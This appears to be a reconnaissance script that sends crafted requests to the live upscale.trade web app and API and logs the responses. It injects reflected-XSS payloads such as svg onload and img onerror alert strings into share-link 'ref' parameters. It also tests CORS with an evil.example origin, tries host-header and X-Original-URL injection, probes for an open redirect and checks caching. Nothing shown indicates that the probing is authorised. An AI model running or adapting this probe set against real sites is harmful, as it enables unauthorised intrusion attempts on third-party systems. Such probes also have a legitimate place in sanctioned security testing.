const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const CERT='3e1aea2d-1fe5-45db-9f23-c166a890f463';
const XSS1='"><svg/onload=alert(1)>';
const XSS2='</title><script>alert(1)</script>';
const XSS3="'><img src=x onerror=alert(1)>";
function enc(s){return encodeURIComponent(s);}
const probes=[
 ['baseline_share','https://app.upscale.trade/share/referral/TN0PK',{}],
 ['ref_xss1','https://app.upscale.trade/share/referral/TN0PK?ref='+enc(XSS1),{}],
 ['ref_xss2','https://app.upscale.trade/share/referral/TN0PK?ref='+enc(XSS2),{}],
 ['ref_xss3','https://app.upscale.trade/share/referral/TN0PK?ref='+enc(XSS3),{}],
 ['cert_share','https://app.upscale.trade/share/certificate/'+CERT+'?ref='+enc(XSS1),{}],
 ['pos_share','https://app.upscale.trade/share/position/00000000-0000-0000-0000-000000000001?ref='+enc(XSS1),{}],
 ['cors_config','https://app.upscale.trade/api/config',{'Origin':'https://evil.example'}],
 ['cors_user','https://app.upscale.trade/api/user',{'Origin':'https://evil.example'}],
 ['cors_api_config','https://api.upscale.trade/config',{'Origin':'https://evil.example'}],
 ['click_landing','https://upscale.trade/',{}],
 ['hosthdr_landing','https://upscale.trade/',{'X-Forwarded-Host':'evil.example'}],
 ['hosthdr_abs','https://upscale.trade/',{'X-Original-URL':'https://evil.example/'}],
 ['redirect_ref','https://app.upscale.trade/share/referral/TN0PK?ref=https%3A%2F%2Fevil.example',{}],
 ['share_cache','https://app.upscale.trade/share/referral/TN0PK?cb=99991',{}],
 ['landing_cache','https://upscale.trade/?cb=99991',{}]
];
(async()=>{
 for(const [tag,url,h] of probes){
  try{
   const hs=Object.assign({'user-agent':UA},h);
   const r=await fetch(url,{headers:hs,redirect:'manual'});
   const t=await r.text();
   const hd={}; for(const k of ['location','access-control-allow-origin','access-control-allow-credentials','x-frame-options','content-security-policy','cf-cache-status','cache-control','content-type']) hd[k]=r.headers.get(k);
   console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'HDR',JSON.stringify(hd));
   if(tag.startsWith('ref_')||tag==='baseline_share'||tag==='cert_share'||tag==='pos_share'){
     const i=t.indexOf('TN0PK'); const j=t.indexOf('alert(1)');
     console.log('  REFCTX@TN0PK:', i>=0? t.slice(Math.max(0,i-200),i+300).replace(/\n/g,' '):'none');
     console.log('  REFCTX@alert:', j>=0? t.slice(Math.max(0,j-250),j+250).replace(/\n/g,' '):'none');
   }
   if(tag==='hosthdr_landing'||tag==='hosthdr_abs') console.log('  BODYHEAD:', t.slice(0,300).replace(/\n/g,' '));
  }catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,160));}
 }
})();
